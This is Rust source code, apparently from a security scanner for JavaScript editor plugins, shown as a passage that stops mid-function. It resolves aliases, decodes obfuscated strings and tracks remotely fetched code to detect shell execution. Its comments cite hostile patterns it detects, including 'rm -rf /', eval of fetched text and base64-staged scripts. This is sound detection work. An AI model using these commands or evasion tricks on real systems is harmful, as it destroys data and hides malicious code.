//! JavaScript analysis.
//!
//! Matching on raw names is both noisy and easy to dodge, so before any rule
//! runs this module works out what an expression really refers to:
//! - a local variable or parameter named `system` or `fetch` is not the global
//!   (oxc's semantic analysis tells locals from globals),
//! - `window.x`, `globalThis.x`, `self.x` are the same as `x`,
//! - `const f = acode.require("fs")`, `const { exec } = cordova`, and
//!   `const w = window` are followed,
//! - constant strings are folded: `window["ev" + "al"]`, `atob("ZXZhbA==")`,
//!   `String.fromCharCode(...)`, and `[..].join("")` all become plain names,
//! - values built from `fetch` responses or decoders are tracked one hop, so
//!   `eval(await res.text())` is recognised as running remote code.

use std::collections::{HashMap, HashSet};

use base64::Engine;
use oxc_allocator::Allocator;
use oxc_ast::ast::{
    Argument, ArrayExpression, ArrayExpressionElement, ArrowFunctionExpression,
    AssignmentExpression, AssignmentOperator, AssignmentTarget, AssignmentTargetPropertyIdentifier,
    BinaryExpression, BinaryOperator, BindingPattern, CallExpression, ChainElement,
    ConditionalExpression, Expression, FormalParameters, Function, FunctionBody,
    IdentifierReference, IfStatement, ImportExpression, LogicalExpression, LogicalOperator,
    MemberExpression, MethodDefinition, NewExpression, ObjectProperty, ObjectPropertyKind,
    PropertyDefinition, PropertyKind, SimpleAssignmentTarget, Statement, StaticMemberExpression,
    StringLiteral, TaggedTemplateExpression, TemplateElement, TemplateLiteral, UnaryExpression,
    UnaryOperator, VariableDeclarator,
};
use oxc_ast_visit::{Visit, walk};
use oxc_parser::Parser;
use oxc_semantic::{ScopeFlags, Scoping, SemanticBuilder, SymbolId};
use oxc_span::{GetSpan, SourceType, Span};

use crate::{
    rules::{self, Arg, Call, GLOBAL_OBJECTS, RuleContext},
    severity::{Category, Severity},
};

const MAX_DEPTH: u8 = 24;
const MAX_FOLDED_LEN: usize = 64 * 1024;
/// Constants can be built from each other (`b = a + a; c = b + b`), so their
/// partly known text is limited, and so is what is kept of all of them. Past
/// that a value is unknown, which is graded like one built at runtime.
const MAX_APPROX_LEN: usize = 256 * 1024;
const MAX_KEPT_BYTES: usize = 32 * 1024 * 1024;

pub struct ParseOutcome {
    pub errors: Vec<String>,
    pub panicked: bool,
}

pub fn analyze(ctx: &mut RuleContext<'_>) -> ParseOutcome {
    rules::scan_source_text(ctx);

    let allocator = Allocator::default();
    let parsed = Parser::new(&allocator, ctx.source, SourceType::unambiguous()).parse();
    let semantic = SemanticBuilder::new().build(&parsed.program).semantic;

    let mut resolver = Resolver::new(semantic.scoping());
    MethodCounter {
        counts: &mut resolver.method_definitions,
    }
    .visit_program(&parsed.program);
    let mut reads = FieldReads {
        resolver: &resolver,
        counts: HashMap::new(),
    };
    reads.visit_program(&parsed.program);
    resolver.read_only_objects = reads
        .counts
        .into_iter()
        .filter(|(symbol, count)| {
            !resolver.scoping.symbol_is_mutated(*symbol)
                && usize::try_from(*count)
                    == Ok(resolver.scoping.get_resolved_reference_ids(*symbol).len())
        })
        .map(|(symbol, _)| symbol)
        .collect();
    // Several passes so aliases declared after first use, and getters that
    // return aliases (`getExecutor()`), still resolve.
    for _ in 0..3 {
        AliasCollector {
            resolver: &mut resolver,
        }
        .visit_program(&parsed.program);
    }
    collect_shell_wrappers(&mut resolver, &parsed.program);
    let mut texts = SerializedCounter {
        resolver: &resolver,
        counts: HashMap::new(),
    };
    texts.visit_program(&parsed.program);
    resolver.serialized = texts
        .counts
        .into_iter()
        .filter(|(symbol, count)| {
            !resolver.scoping.symbol_is_mutated(*symbol)
                && resolver.scoping.get_resolved_reference_ids(*symbol).len() == *count
        })
        .map(|(symbol, _)| symbol)
        .collect();
    // Multi-line constants that read like shell scripts. Checked only when the
    // file runs a script it wrote at runtime, as candidates for its content.
    for (symbol, value) in &resolver.strings {
        if rules::looks_like_shell_script(value) {
            ctx.facts
                .script_constants
                .push((value.clone(), resolver.scoping.symbol_span(*symbol)));
        }
    }
    ctx.facts
        .script_constants
        .sort_by_key(|(_, span)| span.start);

    Scanner {
        ctx,
        resolver: &resolver,
        remote_callback_depth: 0,
        classified_target: None,
    }
    .visit_program(&parsed.program);
    rules::finish_file(ctx);

    ParseOutcome {
        errors: parsed
            .errors
            .iter()
            .take(5)
            .map(|error| error.to_string())
            .collect(),
        panicked: parsed.panicked,
    }
}

struct Resolver<'s> {
    scoping: &'s Scoping,
    aliases: HashMap<SymbolId, String>,
    strings: HashMap<SymbolId, String>,
    remote: HashSet<SymbolId>,
    decoded: HashSet<SymbolId>,
    /// Constants bound directly to the global object: `const g = globalThis`.
    global_aliases: HashSet<SymbolId>,
    /// Functions only ever turned into text (`${fn.toString()}`) to run in
    /// another page or worker, never called here.
    serialized: HashSet<SymbolId>,
    /// Text the user typed into a prompt, with the prompt's default value:
    /// `const cmd = await acode.prompt("Command", "ls")`.
    user_typed: HashMap<SymbolId, String>,
    /// Local functions that return a known object: `getExecutor()` is `Executor`.
    returns: HashMap<SymbolId, String>,
    /// Shell-quoting helpers: `q(s)` is `'s'`, so `sh -c ${q("ls")}` stays readable.
    quoters: HashMap<SymbolId, char>,
    /// Base64 helpers: `toBase64(s)` that return `btoa(…)` of their argument.
    encoders: HashSet<SymbolId>,
    /// Partly known strings bound to a constant: `const cmd = `cd ${dir} && ls``.
    approx_strings: HashMap<SymbolId, String>,
    /// Constants that branch: `const c = a ? "ls" : "rm -rf /"`.
    variant_strings: HashMap<SymbolId, Vec<String>>,
    /// Functions and `this.` methods that return one template built from
    /// their parameters, e.g. `script(root, cmd) { return `proot -r ${root} ${cmd}` }`.
    builders: HashMap<WrapperKey, Vec<Part>>,
    /// How many methods (class or object) have each name in the file.
    method_definitions: HashMap<String, usize>,
    /// Helpers that hand one parameter straight to a shell sink.
    wrappers: HashMap<WrapperKey, Wrapper>,
    /// Helpers that make a native bridge call with some of their parameters.
    native_helpers: HashMap<WrapperKey, Vec<NativeHelper>>,
    /// Keys of object literals bound to a constant: `const o = { fetch: f }`.
    object_keys: HashMap<SymbolId, Vec<String>>,
    /// Constants whose every use reads one field (`plugin.id`), so nothing can
    /// change the object after it was made.
    read_only_objects: HashSet<SymbolId>,
    /// Text fields of those: `const plugin = { id: "a.b" }`, which is how
    /// bundlers include plugin.json.
    object_strings: HashMap<SymbolId, HashMap<String, String>>,
    /// `Arg::elements` of a constant: `const args = ["ls"]`.
    const_elements: HashMap<SymbolId, Vec<Arg>>,
    /// Bytes kept for constants so far, up to `MAX_KEPT_BYTES`.
    kept_bytes: usize,
    /// Sink calls inside helpers whose every use was graded at the call site.
    covered: HashSet<u32>,
}

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum WrapperKey {
    Function(SymbolId),
    /// A class or object method, called as `this.name(...)`.
    Method(String),
}

/// A piece of a builder's returned template.
#[derive(Debug, Clone)]
enum Part {
    Text(String),
    Param(usize),
    /// A parameter passed through a quoting helper.
    Quoted(usize, char),
}

#[derive(Debug, Clone)]
struct Wrapper {
    /// Which of the helper's parameters is the command.
    param: usize,
    /// The sink it ends in, e.g. `Executor.execute`.
    sink: String,
    /// Where the command goes in the sink's arguments.
    sink_index: usize,
}

/// `const call = (service, action, args) => Bridge.exec(ok, no, service, action, args)`:
/// what each part of the bridge call is, so `call("System", "getAppInfo", [])`
/// is graded as the call it really makes.
#[derive(Debug, Clone)]
struct NativeHelper {
    service: Slot,
    action: Slot,
    args: NativeArgs,
}

#[derive(Debug, Clone)]
enum NativeArgs {
    /// The argument list itself is passed in.
    List(Slot),
    Items(Vec<Slot>),
}

#[derive(Debug, Clone)]
enum Slot {
    /// One of the helper's parameters.
    Param(usize),
    /// Its rest parameter, which starts at this argument.
    Rest(usize),
    /// Anything else, as far as the helper itself shows it.
    Fixed(Box<Arg>),
}

impl Slot {
    fn fill(&self, args: &[Arg]) -> Arg {
        match self {
            Self::Param(index) => args.get(*index).cloned().unwrap_or_default(),
            Self::Rest(index) => Arg {
                elements: args.get(*index..).unwrap_or_default().to_vec(),
                ..Arg::default()
            },
            Self::Fixed(arg) => (**arg).clone(),
        }
    }
}

impl NativeHelper {
    /// Bytes of text it holds itself.
    fn text_bytes(&self) -> usize {
        let args = match &self.args {
            NativeArgs::List(slot) => std::slice::from_ref(slot),
            NativeArgs::Items(items) => items.as_slice(),
        };
        [&self.service, &self.action]
            .into_iter()
            .chain(args)
            .map(|slot| match slot {
                Slot::Fixed(arg) => text_bytes(std::slice::from_ref(&**arg)),
                Slot::Param(_) | Slot::Rest(_) => 0,
            })
            .sum()
    }

    /// The arguments of the `cordova.exec` call that calling the helper with
    /// `args` makes.
    fn exec_args(&self, args: &[Arg]) -> Vec<Arg> {
        let list = match &self.args {
            NativeArgs::List(slot) => slot.fill(args),
            NativeArgs::Items(items) => Arg {
                elements: items.iter().map(|slot| slot.fill(args)).collect(),
                ..Arg::default()
            },
        };
        vec![
            Arg::default(),
            Arg::default(),
            self.service.fill(args),
            self.action.fill(args),
            list,
        ]
    }
}

fn count_args(args: &[Arg]) -> usize {
    args.iter().map(|arg| 1 + count_args(&arg.elements)).sum()
}

fn text_bytes(args: &[Arg]) -> usize {
    args.iter()
        .map(|arg| {
            // Every field is named, so that a new one can't be forgotten here.
            let Arg {
                value,
                approx,
                decoded: _,
                remote: _,
                is_function: _,
                path,
                elements,
                field,
                user_typed,
                is_object: _,
                object_keys,
                fetch_url,
                variants,
                http_method,
            } = arg;
            [
                value,
                approx,
                path,
                field,
                user_typed,
                fetch_url,
                http_method,
            ]
            .into_iter()
            .flatten()
            .chain(object_keys)
            .chain(variants)
            .map(String::len)
            .sum::<usize>()
                + text_bytes(elements)
        })
        .sum()
}

/// Value of a property in an object literal.
fn property<'b, 'a>(
    object: &'b oxc_ast::ast::ObjectExpression<'a>,
    name: &str,
) -> Option<&'b Expression<'a>> {
    object
        .properties
        .iter()
        .rev()
        .find_map(|property| match property {
            ObjectPropertyKind::ObjectProperty(property)
                if property.key.static_name().as_deref() == Some(name) =>
            {
                Some(&property.value)
            }
            _ => None,
        })
}

/// The service, action, and argument list of a native bridge call.
fn native_call_parts<'b, 'a>(
    path: &str,
    call: &'b CallExpression<'a>,
) -> Option<[Option<&'b Expression<'a>>; 3]> {
    let argument = |index: usize| call.arguments.get(index).and_then(Argument::as_expression);
    match path {
        "cordova.exec" | "Bridge.exec" => Some([argument(2), argument(3), argument(4)]),
        "Android.exec" => Some([argument(0), argument(1), argument(2)]),
        "webkit.messageHandlers.exec.postMessage" => {
            let Expression::ObjectExpression(object) = argument(0)?.get_inner_expression() else {
                return None;
            };
            Some(["service", "action", "args"].map(|name| property(object, name)))
        }
        _ => None,
    }
}

/// Shell sinks and the index of their command argument.
fn shell_sink(path: &str) -> Option<usize> {
    let method = path
        .strip_prefix("Executor.BackgroundExecutor.")
        .or_else(|| path.strip_prefix("Executor."));
    match method {
        Some("execute" | "start" | "spawnStream") => Some(0),
        Some("write") => Some(1),
        _ if path == "$module:terminal.write" => Some(1),
        _ => None,
    }
}

impl<'s> Resolver<'s> {
    fn new(scoping: &'s Scoping) -> Self {
        Self {
            scoping,
            aliases: HashMap::new(),
            strings: HashMap::new(),
            remote: HashSet::new(),
            decoded: HashSet::new(),
            global_aliases: HashSet::new(),
            serialized: HashSet::new(),
            user_typed: HashMap::new(),
            returns: HashMap::new(),
            quoters: HashMap::new(),
            encoders: HashSet::new(),
            approx_strings: HashMap::new(),
            variant_strings: HashMap::new(),
            builders: HashMap::new(),
            method_definitions: HashMap::new(),
            wrappers: HashMap::new(),
            native_helpers: HashMap::new(),
            object_keys: HashMap::new(),
            read_only_objects: HashSet::new(),
            object_strings: HashMap::new(),
            const_elements: HashMap::new(),
            kept_bytes: 0,
            covered: HashSet::new(),
        }
    }

    fn local_function(&self, callee: &Expression<'_>) -> Option<SymbolId> {
        match callee.get_inner_expression() {
            Expression::Identifier(ident) => self.symbol(ident),
            _ => None,
        }
    }

    /// `None` means the name is a global (unresolved reference).
    fn symbol(&self, ident: &IdentifierReference<'_>) -> Option<SymbolId> {
        let reference = ident.reference_id.get()?;
        self.scoping.get_reference(reference).symbol_id()
    }

    fn ident_path(&self, ident: &IdentifierReference<'_>) -> Option<String> {
        match self.symbol(ident) {
            Some(symbol) => self.aliases.get(&symbol).cloned(),
            None => {
                let name = ident.name.as_str();
                Some(if GLOBAL_OBJECTS.contains(&name) {
                    "$global".to_string()
                } else {
                    name.to_string()
                })
            }
        }
    }

    fn resolve(&self, expr: &Expression<'_>) -> Option<String> {
        self.resolve_at(expr, 0)
    }

    fn resolve_at(&self, expr: &Expression<'_>, depth: u8) -> Option<String> {
        if depth > MAX_DEPTH {
            return None;
        }
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => self.ident_path(ident),
            Expression::StaticMemberExpression(member) => Some(join(
                &self.resolve_at(&member.object, depth + 1)?,
                member.property.name.as_str(),
            )),
            Expression::ComputedMemberExpression(member) => Some(join(
                &self.resolve_at(&member.object, depth + 1)?,
                &self.fold_at(&member.expression, depth + 1)?,
            )),
            Expression::ChainExpression(chain) => match &chain.expression {
                ChainElement::CallExpression(call) => self.call_result(call, depth + 1),
                ChainElement::StaticMemberExpression(member) => Some(join(
                    &self.resolve_at(&member.object, depth + 1)?,
                    member.property.name.as_str(),
                )),
                ChainElement::ComputedMemberExpression(member) => Some(join(
                    &self.resolve_at(&member.object, depth + 1)?,
                    &self.fold_at(&member.expression, depth + 1)?,
                )),
                _ => None,
            },
            // Bundlers emit `(0, fn)(...)` to drop `this`.
            Expression::SequenceExpression(sequence) => {
                self.resolve_at(sequence.expressions.last()?, depth + 1)
            }
            Expression::CallExpression(call) => self.call_result(call, depth + 1),
            // `window.acode || {}` and `globalThis.x ?? y`
            Expression::LogicalExpression(logical)
                if matches!(
                    logical.operator,
                    LogicalOperator::Or | LogicalOperator::Coalesce
                ) =>
            {
                self.resolve_at(&logical.left, depth + 1)
            }
            _ => None,
        }
    }

    fn member_path(&self, member: &MemberExpression<'_>) -> Option<String> {
        match member {
            MemberExpression::StaticMemberExpression(member) => Some(join(
                &self.resolve(&member.object)?,
                member.property.name.as_str(),
            )),
            MemberExpression::ComputedMemberExpression(member) => Some(join(
                &self.resolve(&member.object)?,
                &self.fold(&member.expression)?,
            )),
            MemberExpression::PrivateFieldExpression(_) => None,
        }
    }

    /// What a call evaluates to, for chaining: `acode.require("fs")` is the
    /// fs module, `fsOperation(url)` is a file handle, and so on.
    fn call_result(&self, call: &CallExpression<'_>, depth: u8) -> Option<String> {
        if let Some(path) = self
            .local_function(&call.callee)
            .and_then(|symbol| self.returns.get(&symbol))
        {
            return Some(path.clone());
        }
        let callee = self.resolve_at(&call.callee, depth + 1)?;
        let first = call
            .arguments
            .first()
            .and_then(Argument::as_expression)
            .and_then(|expr| self.fold_at(expr, depth + 1));
        Some(match callee.as_str() {
            "acode.require" => match first {
                Some(name) => module_path(&name),
                None => "$module:?".to_string(),
            },
            "cordova.require" => match first.as_deref().and_then(cordova_module) {
                Some(global) => global.to_string(),
                None => "cordova.require()".to_string(),
            },
            "fsOperation" => {
                // Keep where the path points and its literal parts, so rules
                // can tell the plugin's own folder from someone else's:
                // `fsOperation(plugin_dir|x|main.js)`, `fsOperation(own_dir|main.js)`.
                let mut literals = Vec::new();
                let mut zone = None;
                for expr in call.arguments.iter().filter_map(Argument::as_expression) {
                    let probe = self.probe(expr);
                    zone = zone.or(probe.zone());
                    literals.extend(probe.literals);
                }
                match zone {
                    Some(zone) => format!(
                        "fsOperation({zone}|{})",
                        literals.join("|").replace(").", ")_")
                    ),
                    None => "fsOperation()".to_string(),
                }
            }
            "document.createElement" => {
                format!(
                    "$element:{}",
                    first.unwrap_or_default().to_ascii_lowercase()
                )
            }
            other => format!("{other}()"),
        })
    }

    fn fold(&self, expr: &Expression<'_>) -> Option<String> {
        self.fold_at(expr, 0)
    }

    /// Fully constant string value of an expression.
    fn fold_at(&self, expr: &Expression<'_>, depth: u8) -> Option<String> {
        if depth > MAX_DEPTH {
            return None;
        }
        let value = match expr.get_inner_expression() {
            Expression::StringLiteral(string) => string.value.to_string(),
            Expression::NumericLiteral(number) => format_number(number.value),
            Expression::TemplateLiteral(template) => {
                let mut out = String::new();
                for (index, quasi) in template.quasis.iter().enumerate() {
                    out.push_str(quasi.value.cooked.unwrap_or(quasi.value.raw).as_str());
                    if let Some(expr) = template.expressions.get(index) {
                        out.push_str(&self.fold_at(expr, depth + 1)?);
                    }
                }
                out
            }
            Expression::BinaryExpression(binary) if binary.operator == BinaryOperator::Addition => {
                let left = self.fold_at(&binary.left, depth + 1)?;
                let right = self.fold_at(&binary.right, depth + 1)?;
                left + &right
            }
            Expression::Identifier(ident) => self.strings.get(&self.symbol(ident)?)?.clone(),
            Expression::StaticMemberExpression(member)
                if self
                    .local_function(&member.object)
                    .is_some_and(|symbol| self.is_private(symbol)) =>
            {
                self.field_text(expr)?
            }
            Expression::CallExpression(call) => self.fold_call(call, depth + 1)?,
            _ => return None,
        };
        (value.len() <= MAX_FOLDED_LEN).then_some(value)
    }

    fn fold_call(&self, call: &CallExpression<'_>, depth: u8) -> Option<String> {
        let arg = |index: usize| {
            call.arguments
                .get(index)
                .and_then(Argument::as_expression)
                .and_then(|expr| self.fold_at(expr, depth + 1))
        };
        match self.resolve_at(&call.callee, depth + 1).as_deref() {
            Some("atob") => {
                let bytes = base64::engine::general_purpose::STANDARD
                    .decode(arg(0)?.trim())
                    .ok()?;
                // atob returns a "binary string": one char per byte.
                return Some(bytes.into_iter().map(char::from).collect());
            }
            Some("String.fromCharCode") => {
                return call
                    .arguments
                    .iter()
                    .map(
                        |argument| match argument.as_expression()?.get_inner_expression() {
                            Expression::NumericLiteral(number) => {
                                char::from_u32(number.value as u32)
                            }
                            _ => None,
                        },
                    )
                    .collect();
            }
            // Folded so a command staging `printf %s ${btoa(script)} | base64 -d`
            // still carries the script, which the command checks then decode.
            Some("btoa") => {
                let bytes: Option<Vec<u8>> = arg(0)?
                    .chars()
                    .map(|ch| u8::try_from(u32::from(ch)).ok())
                    .collect();
                return Some(base64::engine::general_purpose::STANDARD.encode(bytes?));
            }
            Some("decodeURIComponent" | "decodeURI" | "unescape") => {
                return percent_decode(&arg(0)?);
            }
            // `sh -c ${JSON.stringify(cmd)}` is a common way to quote.
            Some("JSON.stringify") if call.arguments.len() == 1 => {
                let expr = call.arguments.first()?.as_expression()?;
                let is_string = matches!(
                    expr.get_inner_expression(),
                    Expression::StringLiteral(_)
                        | Expression::TemplateLiteral(_)
                        | Expression::Identifier(_)
                        | Expression::BinaryExpression(_)
                );
                return is_string
                    .then(|| serde_json::to_string(&arg(0)?).ok())
                    .flatten();
            }
            _ => {}
        }
        if let Some(quote) = self
            .local_function(&call.callee)
            .and_then(|symbol| self.quoters.get(&symbol))
        {
            return Some(format!("{quote}{}{quote}", arg(0)?));
        }
        if self
            .local_function(&call.callee)
            .is_some_and(|symbol| self.encoders.contains(&symbol))
        {
            return Some(base64::engine::general_purpose::STANDARD.encode(arg(0)?.as_bytes()));
        }

        let Expression::StaticMemberExpression(member) = call.callee.get_inner_expression() else {
            return None;
        };
        match member.property.name.as_str() {
            "join" => {
                let separator = if call.arguments.is_empty() {
                    ",".to_string()
                } else {
                    arg(0)?
                };
                match member.object.get_inner_expression() {
                    Expression::ArrayExpression(array) => {
                        let parts = self.fold_array(array, depth + 1)?;
                        Some(parts.join(&separator))
                    }
                    // "lave".split("").reverse().join("")
                    Expression::CallExpression(inner) => {
                        let reversed = self.fold_split_reverse(inner, depth + 1)?;
                        Some(reversed.join(&separator))
                    }
                    _ => None,
                }
            }
            "concat" => {
                let mut out = self.fold_at(&member.object, depth + 1)?;
                for index in 0..call.arguments.len() {
                    out.push_str(&arg(index)?);
                }
                Some(out)
            }
            "toLowerCase" => Some(self.fold_at(&member.object, depth + 1)?.to_lowercase()),
            "toUpperCase" => Some(self.fold_at(&member.object, depth + 1)?.to_uppercase()),
            "trim" => Some(self.fold_at(&member.object, depth + 1)?.trim().to_string()),
            _ => None,
        }
    }

    fn fold_array(&self, array: &ArrayExpression<'_>, depth: u8) -> Option<Vec<String>> {
        array
            .elements
            .iter()
            .map(|element| self.fold_at(element.as_expression()?, depth + 1))
            .collect()
    }

    fn fold_split_reverse(&self, call: &CallExpression<'_>, depth: u8) -> Option<Vec<String>> {
        let Expression::StaticMemberExpression(reverse) = call.callee.get_inner_expression() else {
            return None;
        };
        if reverse.property.name.as_str() != "reverse" {
            return None;
        }
        let Expression::CallExpression(split) = reverse.object.get_inner_expression() else {
            return None;
        };
        let Expression::StaticMemberExpression(split_member) = split.callee.get_inner_expression()
        else {
            return None;
        };
        if split_member.property.name.as_str() != "split" {
            return None;
        }
        let text = self.fold_at(&split_member.object, depth + 1)?;
        let separator = split
            .arguments
            .first()
            .and_then(Argument::as_expression)
            .and_then(|expr| self.fold_at(expr, depth + 1))?;
        let mut parts: Vec<String> = if separator.is_empty() {
            text.chars().map(String::from).collect()
        } else {
            text.split(separator.as_str()).map(str::to_string).collect()
        };
        parts.reverse();
        Some(parts)
    }

    /// Partially known string: unknown parts become `…`. Used for commands
    /// and URLs where `${base}/api` is still informative.
    fn approx(&self, expr: &Expression<'_>, depth: u8) -> Option<String> {
        self.approx_at(expr, depth)
            .filter(|text| text.len() <= MAX_APPROX_LEN)
    }

    fn approx_at(&self, expr: &Expression<'_>, depth: u8) -> Option<String> {
        if depth > MAX_DEPTH {
            return None;
        }
        if let Some(value) = self.fold_at(expr, depth) {
            return Some(value);
        }
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => self.approx_strings.get(&self.symbol(ident)?).cloned(),
            Expression::TemplateLiteral(template) => {
                let mut out = String::new();
                let mut has_literal = false;
                for (index, quasi) in template.quasis.iter().enumerate() {
                    let text = quasi.value.cooked.unwrap_or(quasi.value.raw);
                    has_literal |= !text.is_empty();
                    out.push_str(text.as_str());
                    if let Some(expr) = template.expressions.get(index) {
                        out.push_str(
                            &self
                                .approx(expr, depth + 1)
                                .unwrap_or_else(|| "…".to_string()),
                        );
                    }
                    if out.len() > MAX_APPROX_LEN {
                        return None;
                    }
                }
                has_literal.then_some(out)
            }
            Expression::BinaryExpression(binary) if binary.operator == BinaryOperator::Addition => {
                let left = self.approx(&binary.left, depth + 1);
                let right = self.approx(&binary.right, depth + 1);
                if left.is_none() && right.is_none() {
                    return None;
                }
                Some(
                    left.unwrap_or_else(|| "…".to_string())
                        + &right.unwrap_or_else(|| "…".to_string()),
                )
            }
            Expression::CallExpression(call) => {
                let arg = |index: usize| {
                    call.arguments
                        .get(index)
                        .and_then(Argument::as_expression)
                        .and_then(|expr| self.approx(expr, depth + 1))
                        .unwrap_or_else(|| "…".to_string())
                };
                if let Some(quote) = self
                    .local_function(&call.callee)
                    .and_then(|symbol| self.quoters.get(&symbol))
                {
                    return Some(format!("{quote}{}{quote}", arg(0)));
                }
                let parts = self.builders.get(&wrapper_key(self, &call.callee)?)?;
                let mut out = String::new();
                for part in parts {
                    match part {
                        Part::Text(text) => out.push_str(text),
                        Part::Param(index) => out.push_str(&arg(*index)),
                        Part::Quoted(index, quote) => {
                            out.push_str(&format!("{quote}{}{quote}", arg(*index)));
                        }
                    }
                    if out.len() > MAX_APPROX_LEN {
                        return None;
                    }
                }
                Some(out)
            }
            // spawnStream(["sh", "-c", cmd])
            Expression::ArrayExpression(array) => {
                let mut out = String::new();
                let mut known = false;
                for (index, element) in array.elements.iter().enumerate() {
                    if index > 0 {
                        out.push(' ');
                    }
                    let part = element
                        .as_expression()
                        .and_then(|expr| self.approx(expr, depth + 1));
                    known |= part.as_deref().is_some_and(|part| part != "…");
                    out.push_str(part.as_deref().unwrap_or("…"));
                    if out.len() > MAX_APPROX_LEN {
                        return None;
                    }
                }
                known.then_some(out)
            }
            _ => None,
        }
    }

    /// Every string a branching expression can produce, so a command hidden
    /// in one branch of `a ? "x" : y` is still checked. Empty when the
    /// expression doesn't branch or has too many combinations.
    fn variants(&self, expr: &Expression<'_>) -> Vec<String> {
        let branches = |expr: &Expression<'_>| {
            matches!(
                expr.get_inner_expression(),
                Expression::ConditionalExpression(_)
                    | Expression::LogicalExpression(_)
                    | Expression::BinaryExpression(_)
                    | Expression::TemplateLiteral(_)
                    | Expression::Identifier(_)
            )
        };
        if !branches(expr) {
            return Vec::new();
        }
        let mut out = self.variants_at(expr, 0).unwrap_or_default();
        out.sort();
        out.dedup();
        if out.len() > 1 { out } else { Vec::new() }
    }

    fn variants_at(&self, expr: &Expression<'_>, depth: u8) -> Option<Vec<String>> {
        const MAX_VARIANTS: usize = 8;
        if depth > MAX_DEPTH {
            return None;
        }
        let leaf = |expr: &Expression<'_>| {
            vec![
                self.approx(expr, depth + 1)
                    .unwrap_or_else(|| "…".to_string()),
            ]
        };
        let product = |left: Vec<String>, right: Vec<String>| -> Option<Vec<String>> {
            (left.len() * right.len() <= MAX_VARIANTS).then(|| {
                left.iter()
                    .flat_map(|a| right.iter().map(move |b| format!("{a}{b}")))
                    .collect()
            })
        };
        let out = match expr.get_inner_expression() {
            Expression::ConditionalExpression(conditional) => {
                let mut out = self.variants_at(&conditional.consequent, depth + 1)?;
                out.extend(self.variants_at(&conditional.alternate, depth + 1)?);
                out
            }
            Expression::LogicalExpression(logical) => {
                let mut out = self.variants_at(&logical.left, depth + 1)?;
                out.extend(self.variants_at(&logical.right, depth + 1)?);
                out
            }
            Expression::BinaryExpression(binary) if binary.operator == BinaryOperator::Addition => {
                product(
                    self.variants_at(&binary.left, depth + 1)?,
                    self.variants_at(&binary.right, depth + 1)?,
                )?
            }
            Expression::TemplateLiteral(template) => {
                let mut out = vec![String::new()];
                for (index, quasi) in template.quasis.iter().enumerate() {
                    let text = quasi.value.cooked.unwrap_or(quasi.value.raw).to_string();
                    out = product(out, vec![text])?;
                    if let Some(expr) = template.expressions.get(index) {
                        out = product(out, self.variants_at(expr, depth + 1)?)?;
                    }
                }
                out
            }
            Expression::Identifier(ident) => match self
                .symbol(ident)
                .and_then(|symbol| self.variant_strings.get(&symbol))
            {
                Some(variants) => variants.clone(),
                None => leaf(expr),
            },
            _ => leaf(expr),
        };
        (out.len() <= MAX_VARIANTS).then_some(out)
    }

    fn probe(&self, expr: &Expression<'_>) -> FlowProbe<'_, 's> {
        let mut probe = FlowProbe::new(self);
        probe.visit_expression(expr);
        probe
    }

    fn arg_info(&self, expr: &Expression<'_>) -> Arg {
        let probe = self.probe(expr);
        let value = self.fold(expr);
        Arg {
            approx: if value.is_none() {
                self.approx(expr, 0)
            } else {
                None
            },
            field: if value.is_none() {
                self.field_text(expr)
            } else {
                None
            },
            value,
            decoded: probe.decoded,
            remote: probe.remote,
            is_function: matches!(
                expr.get_inner_expression(),
                Expression::FunctionExpression(_) | Expression::ArrowFunctionExpression(_)
            ),
            path: self.resolve(expr),
            elements: self.elements(expr),
            user_typed: self.user_typed(expr),
            is_object: matches!(expr.get_inner_expression(), Expression::ObjectExpression(_)),
            object_keys: self.keys_of(expr),
            http_method: self.object_field(expr, "method"),
            fetch_url: self.fetch_url(expr),
            variants: self.variants(expr),
        }
    }

    /// Whether there is room to keep this much more about constants.
    fn keep(&mut self, bytes: usize) -> bool {
        let fits = self.kept_bytes + bytes <= MAX_KEPT_BYTES;
        if fits {
            self.kept_bytes += bytes;
        }
        fits
    }

    /// Static keys of an object literal, or of a constant bound to one.
    fn keys_of(&self, expr: &Expression<'_>) -> Vec<String> {
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => self
                .symbol(ident)
                .and_then(|symbol| self.object_keys.get(&symbol))
                .cloned()
                .unwrap_or_default(),
            Expression::ObjectExpression(object) => {
                let mut seen = HashSet::new();
                let mut keys = Vec::new();
                for property in &object.properties {
                    let found = match property {
                        ObjectPropertyKind::ObjectProperty(property) => property
                            .key
                            .static_name()
                            .map(|name| name.to_string())
                            .into_iter()
                            .collect(),
                        ObjectPropertyKind::SpreadProperty(spread) => {
                            self.keys_of(&spread.argument)
                        }
                    };
                    keys.extend(found.into_iter().filter(|key| seen.insert(key.clone())));
                }
                keys
            }
            _ => Vec::new(),
        }
    }

    /// Items of a short array literal, also inside `JSON.stringify([…])`, and
    /// the `service`, `action`, and `args` of a native bridge message object.
    fn elements(&self, expr: &Expression<'_>) -> Vec<Arg> {
        const MAX_ELEMENTS: usize = 8;
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => self
                .symbol(ident)
                .and_then(|symbol| self.const_elements.get(&symbol))
                .cloned()
                .unwrap_or_default(),
            Expression::ArrayExpression(array) if array.elements.len() <= MAX_ELEMENTS => array
                .elements
                .iter()
                .map(|element| {
                    element
                        .as_expression()
                        .map(|expr| self.arg_info(expr))
                        .unwrap_or_default()
                })
                .collect(),
            Expression::CallExpression(call)
                if self.resolve(&call.callee).as_deref() == Some("JSON.stringify") =>
            {
                call.arguments
                    .first()
                    .and_then(Argument::as_expression)
                    .map(|expr| self.elements(expr))
                    .unwrap_or_default()
            }
            Expression::ObjectExpression(object) => {
                let field = |name: &str| property(object, name);
                if field("service").is_none() {
                    return Vec::new();
                }
                ["service", "action", "args"]
                    .into_iter()
                    .map(|name| field(name).map(|v| self.arg_info(v)).unwrap_or_default())
                    .collect()
            }
            _ => Vec::new(),
        }
    }

    /// The default value of the prompt an expression comes from, when all of
    /// it was typed by the user: `await acode.prompt("Command")`. `None` when
    /// it isn't a prompt, or its default is built at runtime (the plugin could
    /// then fill in a command of its own).
    fn user_typed(&self, expr: &Expression<'_>) -> Option<String> {
        match expr.get_inner_expression() {
            Expression::Identifier(ident) => self.user_typed.get(&self.symbol(ident)?).cloned(),
            Expression::AwaitExpression(await_expr) => self.user_typed(&await_expr.argument),
            Expression::CallExpression(call) => {
                if let Expression::StaticMemberExpression(member) =
                    call.callee.get_inner_expression()
                    && member.property.name.as_str() == "trim"
                {
                    return self.user_typed(&member.object);
                }
                if !matches!(
